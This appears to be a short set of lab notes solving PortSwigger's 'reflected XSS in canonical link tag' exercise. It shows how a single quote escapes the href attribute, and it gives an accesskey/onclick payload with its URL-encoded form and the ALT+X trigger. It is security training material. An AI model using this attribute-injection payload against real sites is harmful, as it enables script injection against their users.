---
title: "XSS Reflected in the Canonical Tag | PortSwigger"
description: >-
  XSS Reflected in the Canonical Tag notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# XSS Reflected in the Canonical Tag

### Reflected XSS in Canonical Link Tag

{% embed URL="https://portswigger.net/web-security/cross-site-scripting/contexts/lab-canonical-link-tag" %}

`canonical` tag that reflects in its `href` the value provided in the URL (the `<` and `>` angle brackets are escaped). /
Purpose: Inject an executable **attribute** that calls `alert()` on the home page.

* The source code shows that there is a `canonical` tag that takes `href` from what is put in the URL.

<figure><img src="../../.gitbook/assets/{F3AD865D-19B8-48E4-BA9F-E115C70846BC}.png" alt=""><figcaption></figcaption></figure>

* You can go out with an apostrophe: `' hacking` => `%27hacking`.

```javascript
' hacking
%27hacking
```

<figure><img src="../../.gitbook/assets/{5B4BCBFF-08E0-4660-8E28-08B7703D64CE}.png" alt=""><figcaption></figcaption></figure>

* `accesskey` can be used for pressing a key to trigger the action: `'accesskey='x' onclick='alert(0)`.

```javascript
'accesskey='x'onclick='alert(0)
/?%27accesskey=%27x%27onclick=%27alert(0)
```

<figure><img src="../../.gitbook/assets/{0741082D-3D48-4AB6-AF59-8801A352DEFC}.png" alt=""><figcaption></figcaption></figure>

Action indicated:

```javascript
ALT + X
```

<figure><img src="../../.gitbook/assets/{D9546137-678A-412E-A94E-C728520F3838}.png" alt=""><figcaption></figcaption></figure>
